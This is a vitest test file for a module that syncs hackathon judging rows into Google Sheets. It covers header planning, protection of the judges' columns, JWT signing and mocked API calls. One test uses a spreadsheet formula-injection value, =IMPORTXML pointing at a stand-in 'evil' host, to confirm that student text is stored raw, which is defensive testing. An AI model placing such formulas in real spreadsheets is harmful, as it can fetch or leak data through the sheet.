import { describe, expect, it } from "vitest";
import {
  buildJudgingHeaders,
  firstRowOf,
  judgingTabName,
  planSheetUpdates,
  signServiceAccountJwt,
  syncJudgingSheet,
  type JudgingSheetRow,
} from "./googleSheets";

const SAMPLE_ROW: JudgingSheetRow = {
  teamName: "Team Oduduwa",
  projectName: "CampusPay",
  about: "Fast student dues checkout.",
  why: "Removes long queues.",
  partnerIntegration: "Novac checkout links and webhooks.",
  liveUrl: "https://campuspay.example.com",
  demoUrl: "https://youtu.be/campuspay",
  githubUrl: "https://github.com/oau/campuspay",
  status: "Finalized",
};

function derToPem(der: ArrayBuffer): string {
  const bytes = new Uint8Array(der);
  let bin = "";
  for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]!);
  return `-----BEGIN KEY-----\n${btoa(bin)}\n-----END KEY-----`;
}

describe("google sheets judging sync", () => {
  it("plans headers, appends new teams, and updates existing teams without touching judge columns J-O", () => {
    const first = planSheetUpdates("Judging", "Novac", [], [SAMPLE_ROW]);
    expect(first.added).toBe(1);
    expect(first.updated).toBe(0);
    expect(first.rawUpdates).toEqual([{ range: "'Judging'!A1:O1", values: [buildJudgingHeaders("Novac")] }]);
    expect(first.newRows).toHaveLength(1);

    // Second sync: Team Oduduwa already sits on row 2; a new team is appended by Google.
    const second = planSheetUpdates(
      "Judging",
      "Novac",
      ["Team", "Team Oduduwa"],
      [
        { ...SAMPLE_ROW, projectName: "CampusPay v2" },
        { ...SAMPLE_ROW, teamName: "Olo", projectName: "OloPay", status: "Draft" },
        { ...SAMPLE_ROW, teamName: " olo ", projectName: "Duplicate" },
      ],
    );
    expect(second.updated).toBe(1);
    expect(second.added).toBe(1);
    // Existing row 2 ONLY touches A2:I2 (never J2:O2 where judges grade).
    expect(second.rawUpdates).toEqual([
      { range: "'Judging'!A2:I2", values: [["Team Oduduwa", "CampusPay v2", SAMPLE_ROW.about, SAMPLE_ROW.why, SAMPLE_ROW.partnerIntegration, SAMPLE_ROW.liveUrl, SAMPLE_ROW.demoUrl, SAMPLE_ROW.githubUrl, "Finalized"]] },
    ]);
    expect(second.newRows).toEqual([["Olo", "OloPay", SAMPLE_ROW.about, SAMPLE_ROW.why, SAMPLE_ROW.partnerIntegration, SAMPLE_ROW.liveUrl, SAMPLE_ROW.demoUrl, SAMPLE_ROW.githubUrl, "Draft"]]);
  });

  it("keeps each event on its own tab and reads appended row numbers", () => {
    expect(judgingTabName("Judging", "builders-jam")).toBe("Judging builders-jam");
    expect(judgingTabName("J", "x".repeat(200))).toHaveLength(100);
    expect(firstRowOf("'Judging x'!A5:I7")).toBe(5);
    expect(firstRowOf("'Judging x'!A12:I12")).toBe(12);
    expect(firstRowOf("nonsense")).toBeNull();
  });

  it("signs a valid RS256 service-account JWT and syncs rows with RAW for student text and USER_ENTERED for Total formulas", async () => {
    const pair = (await crypto.subtle.generateKey(
      { name: "RSASSA-PKCS1-v1_5", modulusLength: 2048, publicExponent: new Uint8Array([1, 0, 1]), hash: "SHA-256" },
      true,
      ["sign", "verify"],
    )) as CryptoKeyPair;
    const pem = derToPem((await crypto.subtle.exportKey("pkcs8", pair.privateKey)) as ArrayBuffer);

    const jwt = await signServiceAccountJwt("gdg-sheets@test.iam.gserviceaccount.com", pem, 1_700_000_000);
    expect(jwt.split(".")).toHaveLength(3);

    const calls: Array<{ url: string; body?: string }> = [];
    const mockFetch: typeof fetch = async (input, init) => {
      const url = typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;
      const body = typeof init?.body === "string" ? init.body : undefined;
      calls.push({ url, body });

      if (url.includes("oauth2.googleapis.com/token")) {
        return new Response(JSON.stringify({ access_token: "tok_123", expires_in: 3600 }), { status: 200 });
      }
      if (url.includes("fields=sheets.properties.title")) {
        return new Response(JSON.stringify({ sheets: [{ properties: { title: "Judging" } }] }), { status: 200 });
      }
      if (url.includes(":append")) {
        return new Response(JSON.stringify({ updates: { updatedRange: "'Judging'!A2:I2" } }), { status: 200 });
      }
      if (url.includes("/values/")) {
        return new Response(JSON.stringify({ values: [] }), { status: 200 });
      }
      if (url.includes("values:batchUpdate")) {
        return new Response(JSON.stringify({ totalUpdatedCells: 10 }), { status: 200 });
      }
      return new Response("not found", { status: 404 });
    };

    const result = await syncJudgingSheet(
      { clientEmail: "gdg-sheets@test.iam.gserviceaccount.com", privateKey: pem, spreadsheetId: "sheet-abc", tabName: "Judging" },
      "Novac",
      [{ ...SAMPLE_ROW, about: "=IMPORTXML(\"http://evil\")" }],
      mockFetch,
    );

    expect(result).toEqual({
      synced: 1,
      added: 1,
      updated: 0,
      sheetUrl: "https://docs.google.com/spreadsheets/d/sheet-abc/edit",
    });

    const batchCalls = calls.filter((c) => c.url.includes("values:batchUpdate")).map((c) => JSON.parse(c.body!));
    // Student text (including =IMPORTXML attempt) goes via RAW so Google Sheets never executes it.
    expect(batchCalls[0].valueInputOption).toBe("RAW");
    const append = calls.find((c) => c.url.includes(":append"))!;
    expect(append.url).toContain("valueInputOption=RAW");
    expect(JSON.parse(append.body!).values[0][2]).toBe("=IMPORTXML(\"http://evil\")");
    // The only USER_ENTERED write is our own Total formula, on the row Google appended to.
    expect(batchCalls[1].valueInputOption).toBe("USER_ENTERED");
    expect(batchCalls[1].data).toEqual([{ range: "'Judging'!N2", values: [['=IF(COUNTA(J2:M2)=0,"",SUM(J2:M2))']] }]);
  });
});
